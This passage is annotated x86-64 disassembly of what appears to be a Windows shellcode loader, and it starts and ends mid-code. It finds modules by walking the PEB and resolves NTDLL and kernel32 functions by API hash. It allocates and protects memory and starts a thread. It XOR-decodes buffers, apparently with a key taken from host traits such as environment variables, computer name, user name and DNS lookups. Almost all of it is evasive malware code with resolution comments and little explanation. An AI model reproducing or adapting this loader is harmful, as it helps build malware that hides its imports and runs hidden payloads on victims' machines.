.L1efb:
    call .Lf50
.L1f00:
    xor edx, edx
.L1f02:
    mov r8d, 1
.L1f08:
    mov qword ptr [r15 + 0x1f0], rax
.L1f0f:
    mov rcx, rax
.L1f12:
    call .L1800
.L1f17:
    mov rcx, qword ptr [r15 + 0x1f0]
.L1f1e:
    mov word ptr [r15 + 0x1f8], ax
.L1f26:
    call .L1430
.L1f2b:
    mov dword ptr [rsp + 0x20], 8
.L1f33:
    mov rcx, r15
.L1f36:
    lea r9, [r15 + 0x208]
.L1f3d:
    mov qword ptr [r15 + 0x200], rax
.L1f44:
    mov r8d, 9
.L1f4a:
    mov rdx, 0xfffffffffffffffe
.L1f51:
    mov qword ptr [rsp + 0x28], 0
.L1f5a:
    call .L33c0
.L1f5f:
    test eax, eax
.L1f61:
    jne .L1b11
.L1f67:
    mov rcx, qword ptr [r15 + 0x208]
.L1f6e:
    test rcx, rcx
.L1f71:
    je .L1b11
.L1f77:
    movabs rax, 0x7fefffffffff
.L1f81:
    cmp rcx, rax
.L1f84:
    jle short .L1fcb
.L1f86:
    call .L13b0
.L1f8b:
    mov qword ptr [r15 + 0x208], rax
.L1f92:
    jmp .L1b11
.L1f97:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1fa0:
    mov r8, qword ptr [r15]
.L1fa3:
    mov edx, 0x4403dbad   /* API hash 0x4403dbad -> RtlUserThreadStart */
.L1fa8:
    mov rcx, r15
.L1fab:
    call .Lf50
.L1fb0:
    mov qword ptr [r15 + 0xf0], rax
.L1fb7:
    mov rcx, rax
.L1fba:
    call .L13b0
.L1fbf:
    mov qword ptr [r15 + 0xf0], rax
.L1fc6:
    jmp .L1ae9
.L1fcb:
    mov r8, qword ptr [r15]
.L1fce:
    mov rcx, r15
.L1fd1:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L1fd6:
    call .Lf50
.L1fdb:
    mov qword ptr [r15 + 0x208], rax
.L1fe2:
    mov rcx, rax
.L1fe5:
    jmp short .L1f86
.L1fe7:
    nop
.L1fe8:
    nop
.L1fe9:
    nop
.L1fea:
    nop
.L1feb:
    nop
.L1fec:
    nop
.L1fed:
    nop
.L1fee:
    nop
.L1fef:
    nop
.L1ff0:
    push rbp
.L1ff1:
    mov r10, rcx
.L1ff4:
    xor eax, eax
.L1ff6:
    mov ecx, 0x63
.L1ffb:
    mov rbp, rsp
.L1ffe:
    push r14
.L2000:
    push r13
.L2002:
    push r12
.L2004:
    push rdi
.L2005:
    push rsi
.L2006:
    push rbx
.L2007:
    and rsp, 0xfffffffffffffff0
.L200b:
    sub rsp, 0x520
.L2012:
    lea r12, [rsp + 0x200]
.L201a:
    mov rdi, r12
.L201d:
    rep stosq
.L2020:
    mov eax, edx
.L2022:
    mov qword ptr [rsp + 0x4e0], r10
.L202a:
    mov qword ptr [rsp + 0x4e8], rax
.L2032:
    mov qword ptr [rsp + 0x4f0], r8
.L203a:
    mov qword ptr [rsp + 0x4f8], r9
.L2042:
    call .L98
.L2047:
    mov qword ptr [rsp + 0x4d8], rax
.L204f:
    mov rdx, qword ptr gs:[0x60]
.L2058:
    movzx eax, byte ptr [rdx + 0xbc]
.L205f:
    and eax, 0x70
.L2062:
    cmp al, 0x70
.L2064:
    je .L24e3
.L206a:
    mov r8, qword ptr [rdx + 0x18]
.L206e:
    jmp short .L2074
.L2070:
    sub r8, 1
.L2074:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L207a:
    jne short .L2070
.L207c:
    movsxd rax, dword ptr [r8 + 0x3c]
.L2080:
    lea rdx, [rax - 0x40]
.L2084:
    cmp rdx, 0x3bf
.L208b:
    ja short .L2070
.L208d:
    cmp dword ptr [r8 + rax], 0x4550
.L2095:
    jne short .L2070
.L2097:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L209c:
    mov rcx, r12
.L209f:
    mov qword ptr [rsp + 0x200], r8
.L20a7:
    call .Lf50
.L20ac:
    mov r8d, 1
.L20b2:
    xor edx, edx
.L20b4:
    mov rcx, rax
.L20b7:
    mov qword ptr [rsp + 0x348], rax
.L20bf:
    call .L1800
.L20c4:
    mov rcx, qword ptr [rsp + 0x348]
.L20cc:
    mov word ptr [rsp + 0x350], ax
.L20d4:
    call .L1430
.L20d9:
    mov r8, qword ptr [rsp + 0x200]
.L20e1:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L20e6:
    mov rcx, r12
.L20e9:
    mov qword ptr [rsp + 0x358], rax
.L20f1:
    call .Lf50
.L20f6:
    mov r8d, 1
.L20fc:
    xor edx, edx
.L20fe:
    mov rcx, rax
.L2101:
    mov qword ptr [rsp + 0x378], rax
.L2109:
    call .L1800
.L210e:
    mov rcx, qword ptr [rsp + 0x378]
.L2116:
    mov word ptr [rsp + 0x380], ax
.L211e:
    call .L1430
.L2123:
    mov r8, qword ptr [rsp + 0x200]
.L212b:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L2130:
    mov rcx, r12
.L2133:
    mov qword ptr [rsp + 0x388], rax
.L213b:
    call .Lf50
.L2140:
    mov r8, qword ptr [rsp + 0x200]
.L2148:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L214d:
    mov rcx, r12
.L2150:
    mov qword ptr [rsp + 0x2c8], rax
.L2158:
    call .Lf50
.L215d:
    mov r8, qword ptr [rsp + 0x200]
.L2165:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L216a:
    mov rcx, r12
.L216d:
    mov qword ptr [rsp + 0x2e0], rax
.L2175:
    call .Lf50
.L217a:
    mov r8, qword ptr [rsp + 0x200]
.L2182:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L2187:
    mov rcx, r12
.L218a:
    mov qword ptr [rsp + 0x2d8], rax
.L2192:
    call .Lf50
.L2197:
    mov r8d, 1
.L219d:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L21a2:
    xor ecx, ecx
.L21a4:
    mov qword ptr [rsp + 0x2c0], rax
.L21ac:
    mov qword ptr [rsp + 0x40], 0
.L21b5:
    mov qword ptr [rsp + 0x48], 0
.L21be:
    call .L1110
.L21c3:
    mov rcx, rax
.L21c6:
    mov qword ptr [rsp + 0x48], rax
.L21cb:
    call .L2c50
.L21d0:
    lea r9, [rsp + 0x40]
.L21d5:
    xor r8d, r8d
.L21d8:
    xor edx, edx
.L21da:
    add eax, eax
.L21dc:
    mov ecx, 1
.L21e1:
    mov word ptr [rsp + 0x40], ax
.L21e6:
    add eax, 2
.L21e9:
    mov word ptr [rsp + 0x42], ax
.L21ee:
    lea rax, [rsp + 0x208]
.L21f6:
    mov qword ptr [rsp + 0x20], rax
.L21fb:
    call qword ptr [rsp + 0x2e0]
.L2202:
    mov r8d, 1
.L2208:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L220d:
    xor ecx, ecx
.L220f:
    mov qword ptr [rsp + 0x50], 0
.L2218:
    mov qword ptr [rsp + 0x58], 0
.L2221:
    call .L1110
.L2226:
    mov rcx, rax
.L2229:
    mov qword ptr [rsp + 0x58], rax
.L222e:
    call .L2c50
.L2233:
    lea r9, [rsp + 0x50]
.L2238:
    xor r8d, r8d
.L223b:
    xor edx, edx
.L223d:
    add eax, eax
.L223f:
    mov ecx, 1
.L2244:
    mov word ptr [rsp + 0x50], ax
.L2249:
    add eax, 2
.L224c:
    mov word ptr [rsp + 0x52], ax
.L2251:
    lea rax, [rsp + 0x210]
.L2259:
    mov qword ptr [rsp + 0x20], rax
.L225e:
    call qword ptr [rsp + 0x2e0]
/* wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) */
.L2265:
    mov edx, 0x7bd7a4ab   /* API hash 0x7bd7a4ab -> WaitForSingleObject */
.L226a:
    mov rcx, r12
.L226d:
    mov r8, qword ptr [rsp + 0x208]
.L2275:
    call .Lf50
.L227a:
    mov r8, qword ptr [rsp + 0x208]
.L2282:
    mov edx, 0x7c671   /* API hash 0x0007c671 -> CreateThread */
.L2287:
    mov rcx, r12
.L228a:
    mov qword ptr [rsp + 0x2a8], rax
.L2292:
    call .Lf50
.L2297:
    mov rdx, qword ptr [rbp + 0x30]
.L229b:
    mov rcx, r12
.L229e:
    mov qword ptr [rsp + 0x278], rax
.L22a6:
    call .L2cd0
.L22ab:
    mov rdx, qword ptr [rax]
.L22ae:
    mov rbx, rax
.L22b1:
    test rdx, rdx
.L22b4:
    jne .L2610
.L22ba:
    mov eax, dword ptr [rbx + 8]
.L22bd:
    test eax, eax
.L22bf:
    jne .L24f2
.L22c5:
    mov rcx, qword ptr [rsp + 0x4c0]
.L22cd:
    test rcx, rcx
.L22d0:
    je .L261d
.L22d6:
    call .L2bc0
.L22db:
    mov r13d, eax
.L22de:
    mov rax, qword ptr [rsp + 0x4c0]
.L22e6:
    mov rdi, rax
.L22e9:
    mov rcx, qword ptr [rsp + 0x4d0]
.L22f1:
    mov edx, dword ptr [rsp + 0x4d0]
.L22f8:
    mov r8d, dword ptr [rsp + 0x508]
.L2300:
    mov dword ptr [rsp + 0x60], edx
.L2304:
    mov esi, ecx
.L2306:
    test r8d, r8d
.L2309:
    je short .L2351
.L230b:
    test rax, rax
.L230e:
    je .L2686
.L2314:
    mov rcx, qword ptr [rsp + 0x510]
.L231c:
    mov dword ptr [rsp + 0x20], r13d
.L2321:
    mov r9, rdi
.L2324:
    mov rdx, rcx
.L2327:
    call .L200
.L232c:
    mov r8, qword ptr [rsp + 0x210]
.L2334:
    mov edx, 0xc5185ab8   /* 0xc5185ab8: unresolved API hash (used with export resolver) */
.L2339:
    mov rcx, r12
.L233c:
    call .Lf50
.L2341:
    mov qword ptr [rsp + 0x2b8], rax
.L2349:
    mov rax, qword ptr [rsp + 0x4c0]
.L2351:
    test rax, rax
.L2354:
    je short .L238e
.L2356:
    test r13d, r13d
.L2359:
    jle short .L238e
.L235b:
    lea r8d, [r13 - 1]
.L235f:
    mov rdx, rdi
.L2362:
    xor eax, eax
.L2364:
    xor r9d, r9d
.L2367:
    add r8, rdi
.L236a:
    jmp short .L237c
.L236c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2370:
    movsxd rcx, eax
.L2373:
    add rdx, 1
.L2377:
    movzx esi, byte ptr [rsp + rcx + 0x60]
.L237c:
    add eax, 1
.L237f:
    xor byte ptr [rdx], sil
.L2382:
    cmp eax, 4
.L2385:
    cmove eax, r9d
.L2389:
    cmp rdx, r8
.L238c:
    jne short .L2370
.L238e:
    mov rcx, qword ptr [rsp + 0x4f0]
.L2396:
    mov dword ptr [rsp + 0x20], r13d
.L239b:
    mov r9, rdi
.L239e:
    mov r8d, dword ptr [rsp + 0x4f8]
.L23a6:
    mov rdx, rcx
.L23a9:
    call .L200
.L23ae:
    mov rax, qword ptr [rsp + 0x4f8]
.L23b6:
    cmp qword ptr [rsp + 0x4c0], 0
.L23bf:
    mov rdx, qword ptr [rsp + 0x4f0]
.L23c7:
    je .L267c
.L23cd:
    lea rax, [rdx + rax - 8]
.L23d2:
    mov rdx, rbx
.L23d5:
    mov rcx, r12
.L23d8:
    mov qword ptr [rsp + 0x500], rax
.L23e0:
    call .L380
.L23e5:
    mov r8, qword ptr [rbx + 0x24]
.L23e9:
    xor edx, edx
.L23eb:
    mov rax, qword ptr gs:[0x30]
.L23f4:
    mov rax, qword ptr [rax + 0x60]
.L23f8:
    mov rcx, qword ptr [rax + 0x30]
.L23fc:
    call qword ptr [rsp + 0x2c8]
.L2403:
    mov r8, qword ptr [rbx + 0x10]
.L2407:
    xor edx, edx
.L2409:
    mov rax, qword ptr gs:[0x30]
.L2412:
    mov rax, qword ptr [rax + 0x60]
.L2416:
    mov rcx, qword ptr [rax + 0x30]
.L241a:
    call qword ptr [rsp + 0x2c8]
.L2421:
    mov r8, qword ptr [rbx + 0x3c]
.L2425:
    xor edx, edx
.L2427:
    mov rax, qword ptr gs:[0x30]
.L2430:
    mov rax, qword ptr [rax + 0x60]
.L2434:
    mov rcx, qword ptr [rax + 0x30]
.L2438:
    call qword ptr [rsp + 0x2c8]
.L243f:
    mov r8, qword ptr [rbx + 0x30]
.L2443:
    xor edx, edx
.L2445:
    mov rax, qword ptr gs:[0x30]
.L244e:
    mov rax, qword ptr [rax + 0x60]
.L2452:
    mov rcx, qword ptr [rax + 0x30]
.L2456:
    call qword ptr [rsp + 0x2c8]
.L245d:
    mov r8, rbx
.L2460:
    xor edx, edx
.L2462:
    mov rax, qword ptr gs:[0x30]
.L246b:
    mov rax, qword ptr [rax + 0x60]
.L246f:
    mov rcx, qword ptr [rax + 0x30]
.L2473:
    call qword ptr [rsp + 0x2c8]
.L247a:
    mov r8, qword ptr [rsp + 0x510]
.L2482:
    xor edx, edx
.L2484:
    mov rax, qword ptr gs:[0x30]
.L248d:
    mov rax, qword ptr [rax + 0x60]
.L2491:
    mov rcx, qword ptr [rax + 0x30]
.L2495:
    call qword ptr [rsp + 0x2c8]
.L249c:
    mov r8, qword ptr [rsp + 0x4c0]
.L24a4:
    test r8, r8
.L24a7:
    je .L2652
.L24ad:
    mov rax, qword ptr gs:[0x30]
.L24b6:
    mov rax, qword ptr [rax + 0x60]
.L24ba:
    xor edx, edx
.L24bc:
    mov rcx, qword ptr [rax + 0x30]
.L24c0:
    call qword ptr [rsp + 0x2c8]
.L24c7:
    mov rcx, 0xffffffffffffffff
.L24ce:
    mov edx, 0xffffffff
/* wait logic: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) */
.L24d3:
    call qword ptr [rsp + 0x2a8]   /* wait call: WaitForSingleObject((HANDLE)-1, INFINITE) [rcx=-1, edx=-1] (blocking wait variant) */
.L24da:
    xor ecx, ecx
.L24dc:
    call qword ptr [rsp + 0x2c0]
.L24e3:
    lea rsp, [rbp - 0x30]
.L24e7:
    pop rbx
.L24e8:
    pop rsi
.L24e9:
    pop rdi
.L24ea:
    pop r12
.L24ec:
    pop r13
.L24ee:
    pop r14
.L24f0:
    pop rbp
.L24f1:
    ret
.L24f2:
    lea edx, [rax - 1]
.L24f5:
    cmp edx, 1
.L24f8:
    jbe .L26f7
.L24fe:
    cmp eax, 3
.L2501:
    je .L2758
.L2507:
    mov rdx, qword ptr [rbx + 0x10]
.L250b:
    test rdx, rdx
.L250e:
    je .L22c5
.L2514:
    mov ecx, dword ptr [rbx + 0xc]
.L2517:
    test ecx, ecx
.L2519:
    je short .L2535
.L251b:
    xor eax, eax
.L251d:
    jmp short .L2524
.L251f:
    nop
.L2520:
    mov rdx, qword ptr [rbx + 0x10]
.L2524:
    xor byte ptr [rdx + rax], cl
.L2527:
    mov ecx, dword ptr [rbx + 0xc]
.L252a:
    add rax, 1
.L252e:
    cmp ecx, eax
.L2530:
    ja short .L2520
.L2532:
    mov eax, dword ptr [rbx + 8]
.L2535:
    cmp eax, 4
.L2538:
    je .L2866
.L253e:
    lea edx, [rax - 5]
.L2541:
    cmp edx, 1
.L2544:
    jbe .L27d5
.L254a:
    cmp eax, 7
.L254d:
    jne .L22c5
.L2553:
    mov r8, qword ptr [rsp + 0x208]
.L255b:
    mov edx, 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L2560:
    mov rcx, r12
.L2563:
    call .Lf50
.L2568:
    mov r8, qword ptr [rsp + 0x208]
.L2570:
    mov edx, 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L2575:
    mov rcx, r12
.L2578:
    mov qword ptr [rsp + 0x268], rax
.L2580:
    call .Lf50
.L2585:
    mov qword ptr [rsp + 0x270], rax
.L258d:
    call qword ptr [rsp + 0x268]
.L2594:
    mov r13, rax
.L2597:
    test rax, rax
.L259a:
    je .L22c5
.L25a0:
    cmp byte ptr [rax], 0
.L25a3:
    mov rsi, rax
.L25a6:
    jne short .L25c2
.L25a8:
    jmp short .L25ff
.L25aa:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L25b0:
    mov rcx, rsi
.L25b3:
    call .L2bc0
.L25b8:
    lea rsi, [rsi + rax + 1]
.L25bd:
    cmp byte ptr [rsi], 0
.L25c0:
    je short .L25ff
.L25c2:
    mov rdx, qword ptr [rbx + 0x10]
.L25c6:
    mov rcx, rsi
.L25c9:
    call .L2bf0
.L25ce:
    mov rdi, rax
.L25d1:
    test rax, rax
.L25d4:
    je short .L25b0
.L25d6:
    mov rcx, qword ptr [rbx + 0x10]
.L25da:
    call .L2bc0
.L25df:
    lea r14, [rdi + rax + 1]
.L25e4:
    mov rcx, r14
.L25e7:
    call .L2bc0
.L25ec:
    mov rcx, r14
.L25ef:
    mov rdx, rax
.L25f2:
    call .L1900
.L25f7:
    mov qword ptr [rsp + 0x4c0], rax
.L25ff:
    mov rcx, r13
.L2602:
    call qword ptr [rsp + 0x270]
.L2609:
    jmp .L22c5
.L260e:
    .byte 0x66,0x90   /* nop */
.L2610:
    mov rcx, r12
.L2613:
    call .Ld50
.L2618:
    jmp .L22ba
.L261d:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2625:
    mov rax, qword ptr [rsp + 0x4f8]
.L262d:
    mov r13d, 8
.L2633:
    lea rcx, [rdx + rax - 8]
.L2638:
    mov edx, 8
.L263d:
    call .L1900
.L2642:
    mov rdi, rax
.L2645:
    mov rax, qword ptr [rsp + 0x4c0]
.L264d:
    jmp .L22e9
.L2652:
    mov rax, qword ptr gs:[0x30]
.L265b:
    mov rax, qword ptr [rax + 0x60]
.L265f:
    mov r8, rdi
.L2662:
    xor edx, edx
.L2664:
    mov rcx, qword ptr [rax + 0x30]
.L2668:
    call qword ptr [rsp + 0x2c8]
.L266f:
    mov r8, qword ptr [rsp + 0x4c0]
.L2677:
    jmp .L24ad
.L267c:
    lea rax, [rdx + rax - 0x10]
.L2681:
    jmp .L23d2
.L2686:
    mov rax, qword ptr [rsp + 0x4f8]
.L268e:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2696:
    lea r9, [rdx + rax - 8]
.L269b:
    test r13d, r13d
.L269e:
    jle short .L26dd
.L26a0:
    lea r8d, [r13 - 1]
.L26a4:
    mov rdx, r9
.L26a7:
    xor eax, eax
.L26a9:
    xor r10d, r10d
.L26ac:
    add r8, r9
.L26af:
    jmp short .L26c4
.L26b1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L26b8:
    movsxd rcx, eax
.L26bb:
    add rdx, 1
.L26bf:
    movzx ecx, byte ptr [rsp + rcx + 0x60]
.L26c4:
    add eax, 1
.L26c7:
    xor byte ptr [rdx], cl
.L26c9:
    cmp eax, 4
.L26cc:
    cmove eax, r10d
.L26d0:
    cmp r8, rdx
.L26d3:
    jne short .L26b8
.L26d5:
    mov r8d, dword ptr [rsp + 0x508]
.L26dd:
    mov rcx, qword ptr [rsp + 0x510]
.L26e5:
    mov dword ptr [rsp + 0x20], r13d
.L26ea:
    mov rdx, rcx
.L26ed:
    call .L200
.L26f2:
    jmp .L232c
.L26f7:
    mov r8, qword ptr [rsp + 0x208]
.L26ff:
    mov edx, 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L2704:
    mov rcx, r12
.L2707:
    call .Lf50
.L270c:
    xor ecx, ecx
.L270e:
    mov edx, 0x104
.L2713:
    mov qword ptr [rsp + 0x2a0], rax
.L271b:
    call .L1900
.L2720:
    mov dword ptr [rsp + 0x60], 0x104
.L2728:
    xor ecx, ecx
.L272a:
    cmp dword ptr [rbx + 8], 1
.L272e:
    sete cl
.L2731:
    mov qword ptr [rsp + 0x4c0], rax
.L2739:
    mov rdx, rax
.L273c:
    lea r8, [rsp + 0x60]
.L2741:
    add ecx, 1
.L2744:
    call qword ptr [rsp + 0x2a0]
.L274b:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2753:
    jmp .L22cd
.L2758:
    xor r8d, r8d
.L275b:
    lea rdx, [rsp + 0x60]
.L2760:
    mov rcx, r12
.L2763:
    mov byte ptr [rsp + 0x68], 0
.L2768:
    movabs rax, 0x3233697061766461   /* literal "advapi32" */
.L2772:
    mov qword ptr [rsp + 0x60], rax
.L2777:
    call .Lde0
.L277c:
    mov qword ptr [rsp + 0x218], rax
.L2784:
    mov r8, rax
.L2787:
    test rax, rax
.L278a:
    je .L22c5
.L2790:
    mov rcx, r12
.L2793:
    mov edx, 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L2798:
    call .Lf50
.L279d:
    xor ecx, ecx
.L279f:
    mov edx, 0x104
.L27a4:
    mov qword ptr [rsp + 0x230], rax
.L27ac:
    call .L1900
.L27b1:
    mov dword ptr [rsp + 0x38], 0x104
.L27b9:
    lea rdx, [rsp + 0x38]
.L27be:
    mov qword ptr [rsp + 0x4c0], rax
.L27c6:
    mov rcx, rax
.L27c9:
    call qword ptr [rsp + 0x230]
.L27d0:
    jmp .L22c5
.L27d5:
    xor r8d, r8d
.L27d8:
    mov eax, 0x6970
.L27dd:
    lea rdx, [rsp + 0x60]
.L27e2:
    mov rcx, r12
.L27e5:
    mov dword ptr [rsp + 0x60], 0x61736e64   /* literal "dnsa" */
.L27ed:
    mov word ptr [rsp + 0x64], ax
.L27f2:
    mov byte ptr [rsp + 0x66], 0
.L27f7:
    call .Lde0
.L27fc:
    mov edx, 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L2801:
    mov rcx, r12
.L2804:
    mov r8, rax
.L2807:
    mov qword ptr [rsp + 0x228], rax
.L280f:
    call .Lf50
.L2814:
    mov r8, qword ptr [rsp + 0x228]
.L281c:
    mov edx, 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L2821:
    mov rcx, r12
.L2824:
    mov qword ptr [rsp + 0x258], rax
.L282c:
    call .Lf50
.L2831:
    cmp dword ptr [rbx + 8], 6
.L2835:
    mov r8, qword ptr [rbx + 0x10]
.L2839:
    mov rcx, r12
.L283c:
    mov qword ptr [rsp + 0x260], rax
.L2844:
    mov edx, 5
.L2849:
    mov eax, 0x10
.L284e:
    cmove edx, eax
.L2851:
    call .Le70
.L2856:
    mov qword ptr [rsp + 0x4c0], rax
.L285e:
    mov rcx, rax
.L2861:
    jmp .L22cd
.L2866:
    mov edx, 0x3233
.L286b:
    xor r8d, r8d
.L286e:
    mov rcx, r12
.L2871:
    mov byte ptr [rsp + 0x3e], 0
.L2876:
    mov word ptr [rsp + 0x3c], dx
.L287b:
    lea rdx, [rsp + 0x38]
.L2880:
    mov dword ptr [rsp + 0x38], 0x5f327377   /* literal "ws2_" */
.L2888:
    call .Lde0
.L288d:
    mov edx, 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L2892:
    mov rcx, r12
.L2895:
    mov r8, rax
.L2898:
    mov qword ptr [rsp + 0x220], rax
.L28a0:
    call .Lf50
.L28a5:
    mov r8, qword ptr [rsp + 0x220]
.L28ad:
    mov edx, 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L28b2:
    mov rcx, r12
.L28b5:
    mov qword ptr [rsp + 0x238], rax
.L28bd:
    call .Lf50
.L28c2:
    mov r8, qword ptr [rsp + 0x220]
.L28ca:
    mov edx, 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L28cf:
    mov rcx, r12
.L28d2:
    mov qword ptr [rsp + 0x240], rax
.L28da:
    call .Lf50
.L28df:
    mov r8, qword ptr [rsp + 0x220]
.L28e7:
    mov edx, 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L28ec:
    mov rcx, r12
.L28ef:
    mov qword ptr [rsp + 0x248], rax
.L28f7:
    call .Lf50
.L28fc:
    lea rdx, [rsp + 0x60]
.L2901:
    mov ecx, 0x202
.L2906:
    mov qword ptr [rsp + 0x250], rax
.L290e:
    call qword ptr [rsp + 0x238]
.L2915:
    test eax, eax
.L2917:
    jne short .L295c
.L2919:
    mov rcx, qword ptr [rbx + 0x10]
.L291d:
    call qword ptr [rsp + 0x248]
.L2924:
    test rax, rax
.L2927:
    je short .L295c
.L2929:
    mov rax, qword ptr [rax + 0x18]
.L292d:
    mov rax, qword ptr [rax]
.L2930:
    test rax, rax
.L2933:
    je short .L295c
.L2935:
    mov ecx, dword ptr [rax]
.L2937:
    call qword ptr [rsp + 0x250]
.L293e:
    mov rcx, rax
.L2941:
    mov r13, rax
.L2944:
    call .L2bc0
.L2949:
    mov rcx, r13
.L294c:
    mov rdx, rax
.L294f:
    call .L1900
.L2954:
    mov qword ptr [rsp + 0x4c0], rax
.L295c:
    call qword ptr [rsp + 0x240]
.L2963:
    mov rcx, qword ptr [rsp + 0x4c0]
.L296b:
    jmp .L22cd
.L2970:
    push r13
.L2972:
    mov r13, r9
.L2975:
    push r12
.L2977:
    push rbp
.L2978:
    mov rbp, r8
.L297b:
    push rdi
.L297c:
    push rsi
.L297d:
    push rbx
.L297e:
    mov rbx, rdx
.L2981:
    sub rsp, 0x58
.L2985:
    mov r12, qword ptr [rsp + 0xb0]
.L298d:
    mov rdi, qword ptr [rsp + 0xb8]
.L2995:
    mov eax, dword ptr [r12 + 0x308]
.L299d:
    test eax, eax
.L299f:
    jne short .L29c0
.L29a1:
    cmp qword ptr [rbx], 0
.L29a5:
    je .L2a60
.L29ab:
    add rsp, 0x58
.L29af:
    pop rbx
.L29b0:
    pop rsi
.L29b1:
    pop rdi
.L29b2:
    pop rbp
.L29b3:
    pop r12
.L29b5:
    pop r13
.L29b7:
    ret
.L29b8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L29c0:
    mov rdx, qword ptr [r12 + 0x310]
.L29c8:
    mov rsi, rcx
.L29cb:
    mov r8d, 1
.L29d1:
    mov rcx, r12
.L29d4:
    call .Lde0
.L29d9:
    mov qword ptr [rsi], rax
.L29dc:
    mov rdx, rax
.L29df:
    movsxd rax, dword ptr [rax + 0x3c]
.L29e3:
    add rax, rdx
.L29e6:
    mov ecx, dword ptr [rax + 0x50]
.L29e9:
    mov r10d, dword ptr [rax + 0x2c]
.L29ed:
    mov eax, dword ptr [rax + 0x1c]
.L29f0:
    mov qword ptr [rdi + 0x68], r10
.L29f4:
    mov rdx, rcx
.L29f7:
    mov qword ptr [rdi + 0x60], rax
.L29fb:
    mov qword ptr [rdi + 0x58], rcx
.L29ff:
    mov qword ptr [rsp + 0x48], rcx
.L2a04:
    mov rcx, qword ptr [rsi]
.L2a07:
    call .L1900
.L2a0c:
    mov qword ptr [rdi + 0x50], rax
.L2a10:
    mov rax, qword ptr [rsi]
.L2a13:
    test rax, rax
.L2a16:
    je short .L29a1
.L2a18:
    mov qword ptr [rdi + 0x48], rax
.L2a1c:
    lea rax, [rsp + 0x44]
.L2a21:
    mov r8, rsi
.L2a24:
    mov rcx, r12
.L2a27:
    mov qword ptr [rsp + 0x28], rax
.L2a2c:
    lea r9, [rsp + 0x48]
.L2a31:
    mov rdx, 0xffffffffffffffff
.L2a38:
    mov dword ptr [rsp + 0x20], 4
.L2a40:
    mov dword ptr [rsp + 0x44], 0
.L2a48:
    call .L32d0
.L2a4d:
    test eax, eax
.L2a4f:
    jne short .L2a60
.L2a51:
    mov rax, qword ptr [rsi]
.L2a54:
    mov qword ptr [rbx], rax
.L2a57:
    test rax, rax
.L2a5a:
    jne .L29ab
.L2a60:
    mov r8, qword ptr [r12]
.L2a64:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L2a69:
    mov rcx, r12
.L2a6c:
    call .Lf50
.L2a71:
    xor edx, edx
.L2a73:
    mov r8d, 1
.L2a79:
    mov qword ptr [r12 + 0x160], rax
.L2a81:
    mov rcx, rax
.L2a84:
    call .L1800
.L2a89:
    mov rcx, qword ptr [r12 + 0x160]
.L2a91:
    mov word ptr [r12 + 0x168], ax
.L2a9a:
    call .L1430
.L2a9f:
    xor r9d, r9d
.L2aa2:
    mov r8, rbp
.L2aa5:
    mov rcx, r12
.L2aa8:
    mov qword ptr [r12 + 0x170], rax
.L2ab0:
    mov rdx, 0xffffffffffffffff
.L2ab7:
    mov dword ptr [rsp + 0x30], 4
.L2abf:
    mov dword ptr [rsp + 0x28], 0x3000
.L2ac7:
    mov qword ptr [rsp + 0x20], r13
.L2acc:
    call .L2fa0
.L2ad1:
    test eax, eax
.L2ad3:
    jne .L29ab
.L2ad9:
    mov rax, qword ptr [rbp]
.L2add:
    mov qword ptr [rbx], rax
.L2ae0:
    add rsp, 0x58
.L2ae4:
    pop rbx
.L2ae5:
    pop rsi
.L2ae6:
    pop rdi
.L2ae7:
    pop rbp
.L2ae8:
    pop r12
.L2aea:
    pop r13
.L2aec:
    ret
.L2aed:
    nop
.L2aee:
    nop
.L2aef:
    nop
.L2af0:
    xor r8d, r8d
.L2af3:
    test rcx, rcx
.L2af6:
    je short .L2b34
.L2af8:
    movzx edx, byte ptr [rcx]
.L2afb:
    lea r9, [rcx + 1]
.L2aff:
    test dl, dl
.L2b01:
    je short .L2b34
.L2b03:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2b08:
    mov ecx, edx
.L2b0a:
    mov eax, edx
.L2b0c:
    sar dl, 3
.L2b0f:
    add r9, 1
.L2b13:
    sar al, 6
.L2b16:
    and ecx, 0xf
.L2b19:
    and edx, 8
.L2b1c:
    shl r8, 4
.L2b20:
